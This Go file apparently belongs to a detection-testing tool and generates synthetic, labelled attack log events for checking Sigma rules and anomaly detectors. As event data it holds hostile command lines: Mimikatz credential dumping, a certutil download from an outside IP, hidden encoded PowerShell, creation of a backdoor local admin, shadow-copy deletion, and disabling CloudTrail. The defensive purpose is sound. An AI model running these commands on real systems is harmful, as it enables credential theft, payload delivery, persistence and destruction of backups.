package gen

import (
	"fmt"
	"math/rand"
	"time"

	"github.com/Hemanth-UF-CS/threat-stream/services/internal/event"
)

// Scenario is a labelled attack: the events it emits and the detection that
// must fire for it to count as detected.
type Scenario struct {
	Name      string
	Technique string // ATT&CK id the expected detection maps to
	Expect    string // rule id (Sigma) or anomaly detector id
	build     func(o *Org, r *rand.Rand, t time.Time, victim user) []event.Event
}

func label(evs []event.Event, name string) []event.Event {
	for i := range evs {
		if evs[i].Labels == nil {
			evs[i].Labels = map[string]string{}
		}
		evs[i].Labels["scenario"] = name
	}
	return evs
}

func authEv(t time.Time, u, ip, outcome, country string, lat, lon float64) event.Event {
	return event.Event{Time: t, Category: event.Auth, Source: "okta", User: u, SrcIP: ip, Action: "login", Outcome: outcome,
		Fields: event.Fields{"geo.country": country, "geo.lat": f64(lat), "geo.lon": f64(lon), "auth.method": "password"}}
}

func procEv(t time.Time, host, u, img, cl, parent string) event.Event {
	return event.Event{Time: t, Category: event.Process, Source: "sysmon", Host: host, User: u, Action: "process_start",
		Fields: event.Fields{"EventID": "1", "Image": img, "CommandLine": cl, "ParentImage": parent}}
}

func cloudEv(t time.Time, u, ip, src, name string, extra event.Fields) event.Event {
	f := event.Fields{"eventSource": src, "eventName": name, "awsRegion": "us-east-1"}
	for k, v := range extra {
		f[k] = v
	}
	return event.Event{Time: t, Category: event.Cloud, Source: "cloudtrail", User: u, SrcIP: ip, Action: "api_call", Fields: f}
}

// Scenarios is the validated catalogue. Expect values refer to rule ids in
// rules/threatstream/*.yml, rules/sigmahq/*.yml, or anomaly detector ids.
var Scenarios = []Scenario{
	{"ssh_bruteforce", "T1110.001", "ts-corr-bruteforce", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		var out []event.Event
		ip := ext(r)
		for i := 0; i < 40; i++ {
			out = append(out, authEv(t.Add(time.Duration(i)*3*time.Second), v.name, ip, "failure", "NL", 52.37, 4.9))
		}
		return out
	}},
	{"password_spray", "T1110.003", "ts-corr-spray", func(o *Org, r *rand.Rand, t time.Time, _ user) []event.Event {
		var out []event.Event
		ip := ext(r)
		for i := 0; i < 30; i++ {
			u := o.users[(i*7)%len(o.users)]
			out = append(out, authEv(t.Add(time.Duration(i)*10*time.Second), u.name, ip, "failure", "NL", 52.37, 4.9))
		}
		return out
	}},
	{"bruteforce_then_success", "T1110", "ts-corr-bf-success", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		var out []event.Event
		ip := ext(r)
		for i := 0; i < 8; i++ {
			out = append(out, authEv(t.Add(time.Duration(i)*5*time.Second), v.name, ip, "failure", v.country, v.lat, v.lon))
		}
		return append(out, authEv(t.Add(50*time.Second), v.name, ip, "success", v.country, v.lat, v.lon))
	}},
	{"impossible_travel", "T1078", "anomaly-impossible-travel", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{
			authEv(t, v.name, v.homeIP, "success", v.country, v.lat, v.lon),
			authEv(t.Add(8*time.Minute), v.name, ext(r), "success", "AU", -33.87, 151.21),
		}
	}},
	{"off_hours_login", "T1078", "anomaly-login-hour", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		// Inject picks a victim whose working hours are far from t.
		return []event.Event{authEv(t, v.name, v.homeIP, "success", v.country, v.lat, v.lon)}
	}},
	{"port_scan", "T1046", "ts-corr-portscan", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		var out []event.Event
		dst := "10.0.0.50"
		for i := 0; i < 80; i++ {
			out = append(out, event.Event{Time: t.Add(time.Duration(i) * 300 * time.Millisecond), Category: event.Network, Source: "zeek",
				Host: v.host, SrcIP: v.homeIP, DstIP: dst, DstPort: 20 + i*7, Bytes: 60, Action: "connect", Outcome: "failure",
				Fields: event.Fields{"conn_state": "REJ", "proto": "tcp", "bytes_in": "0", "duration_ms": "1"}})
		}
		return out
	}},
	{"data_exfiltration", "T1048", "anomaly-iforest", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{{Time: t, Category: event.Network, Source: "zeek", Host: v.host, User: v.name, SrcIP: v.homeIP,
			DstIP: ext(r), DstPort: 8443, Bytes: 2_400_000_000, Action: "connect", Outcome: "success",
			Fields: event.Fields{"bytes_in": "4096", "duration_ms": "1800000", "proto": "tcp"}}}
	}},
	{"c2_known_bad_ip", "T1071.001", "ts-c2-threat-intel", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{{Time: t, Category: event.Network, Source: "zeek", Host: v.host, User: v.name, SrcIP: v.homeIP,
			DstIP: "198.18.5.66", DstPort: 443, Bytes: 900, Action: "connect", Outcome: "success",
			Fields: event.Fields{"bytes_in": "1200", "duration_ms": "300", "proto": "tcp"}}}
	}},
	{"mimikatz", "T1003.001", "a642964e-bead-4bed-8910-1bb4d63e3b4d", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{procEv(t, v.host, v.name, `C:\Users\Public\m.exe`,
			`m.exe "privilege::debug" "sekurlsa::logonpasswords" exit`, `C:\Windows\System32\cmd.exe`)}
	}},
	{"certutil_download", "T1105", "19b08b1c-861d-4e75-a1ef-ea0c1baf202b", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{procEv(t, v.host, v.name, `C:\Windows\System32\certutil.exe`,
			`certutil.exe -urlcache -split -f http://198.51.100.23/a.exe C:\Users\Public\a.exe`, `C:\Windows\System32\cmd.exe`)}
	}},
	{"encoded_powershell", "T1059.001", "ts-encoded-powershell", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{procEv(t, v.host, v.name, `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe`,
			`powershell.exe -NoP -W Hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA`,
			`C:\Program Files\Microsoft Office\WINWORD.EXE`)}
	}},
	{"local_admin_created", "T1136.001", "ts-new-local-admin", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{
			procEv(t, v.host, v.name, `C:\Windows\System32\net.exe`, `net user svc_backup P@ssw0rd123 /add`, `C:\Windows\System32\cmd.exe`),
			procEv(t.Add(4*time.Second), v.host, v.name, `C:\Windows\System32\net.exe`, `net localgroup administrators svc_backup /add`, `C:\Windows\System32\cmd.exe`),
		}
	}},
	{"shadow_copy_deletion", "T1490", "ts-shadow-copy-delete", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{procEv(t, v.host, v.name, `C:\Windows\System32\vssadmin.exe`, `vssadmin.exe delete shadows /all /quiet`,
			`C:\Windows\System32\cmd.exe`)}
	}},
	{"cloudtrail_disabled", "T1562.008", "4db60cc0-36fb-42b7-9b58-a5b53019fb74", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{cloudEv(t, v.name, ext(r), "cloudtrail.amazonaws.com", "StopLogging", event.Fields{"requestParameters.name": "org-trail"})}
	}},
	{"security_group_opened", "T1562.007", "ts-sg-open-world", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		return []event.Event{cloudEv(t, v.name, ext(r), "ec2.amazonaws.com", "AuthorizeSecurityGroupIngress",
			event.Fields{"requestParameters.cidrIp": "0.0.0.0/0", "requestParameters.fromPort": "22"})}
	}},
	{"lateral_movement", "T1021", "ts-corr-lateral", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		var out []event.Event
		for i := 0; i < 18; i++ {
			out = append(out, event.Event{Time: t.Add(time.Duration(i) * 20 * time.Second), Category: event.Auth, Source: "windows-security",
				User: v.name, Host: o.hosts[(i*5+1)%len(o.hosts)], SrcIP: v.homeIP, Action: "logon", Outcome: "success",
				Fields: event.Fields{"EventID": "4624", "LogonType": "3"}})
		}
		return out
	}},
	{"dns_tunneling", "T1071.004", "ts-corr-dns-tunnel", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		var out []event.Event
		for i := 0; i < 60; i++ {
			sub := randLabel(r, 48)
			out = append(out, event.Event{Time: t.Add(time.Duration(i) * time.Second), Category: event.DNS, Source: "zeek",
				Host: v.host, User: v.name, SrcIP: v.homeIP, Action: "query",
				Fields: event.Fields{"query": sub + ".t.example-c2.net", "qtype": "TXT"}})
		}
		return out
	}},
	{"ransomware_rename", "T1486", "ts-corr-ransomware", func(o *Org, r *rand.Rand, t time.Time, v user) []event.Event {
		var out []event.Event
		for i := 0; i < 120; i++ {
			out = append(out, event.Event{Time: t.Add(time.Duration(i) * 200 * time.Millisecond), Category: event.File, Source: "sysmon",
				Host: v.host, User: v.name, Action: "rename",
				Fields: event.Fields{"EventID": "11", "Image": `C:\Users\Public\svc.exe`,
					"TargetFilename": fmt.Sprintf(`C:\Users\%s\Documents\file%03d.docx.locked`, v.name, i)}})
		}
		return out
	}},
}

func randLabel(r *rand.Rand, n int) string {
	const a = "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, n)
	for i := range b {
		b[i] = a[r.Intn(len(a))]
	}
	return string(b)
}

// Injection is one scheduled scenario run.
type Injection struct {
	Scenario Scenario
	Victim   string
	At       time.Time
	Events   []event.Event
}

// Inject schedules every scenario `rounds` times at random points within d
// and returns the events plus the schedule (ground truth for validation).
func (o *Org) Inject(rounds int, d time.Duration) ([]event.Event, []Injection) {
	r := rand.New(rand.NewSource(o.rng.Int63()))
	var all []event.Event
	var plan []Injection
	used := map[string]bool{}
	for k := 0; k < rounds; k++ {
		for _, s := range Scenarios {
			v := o.users[r.Intn(len(o.users))]
			at := o.start.Add(time.Duration(r.Int63n(int64(d))))
			switch s.Name {
			case "impossible_travel":
				// reasons about a user's history; keep victims distinct
				v = o.users[(k*31+len(plan))%len(o.users)]
			case "off_hours_login":
				// the attack happens at `at`; the victim must be someone for
				// whom that hour is far outside their working day
				v = o.offHoursUser(r, at, used)
			}
			evs := label(s.build(o, r, at, v), s.Name)
			for i := range evs {
				evs[i].Labels["victim"] = v.name
				evs[i].Labels["run"] = fmt.Sprintf("%s-%d", s.Name, k)
			}
			all = append(all, evs...)
			plan = append(plan, Injection{Scenario: s, Victim: v.name, At: at, Events: evs})
		}
	}
	return all, plan
}

// offHoursUser picks an unused victim for whom `at` is far outside their
// working day. Reusing a victim would be unrealistic: their first odd login
// is (correctly) folded into the baseline and makes the next one less odd.
func (o *Org) offHoursUser(r *rand.Rand, at time.Time, used map[string]bool) user {
	h := at.UTC().Hour()
	var cands []user
	for _, u := range o.users {
		// at least 3 hours outside the working window [start, start+9)
		if (h-u.startHour+24+3)%24 >= 15 && !used[u.name] {
			cands = append(cands, u)
		}
	}
	if len(cands) == 0 {
		return o.users[r.Intn(len(o.users))]
	}
	v := cands[r.Intn(len(cands))]
	used[v.name] = true
	return v
}
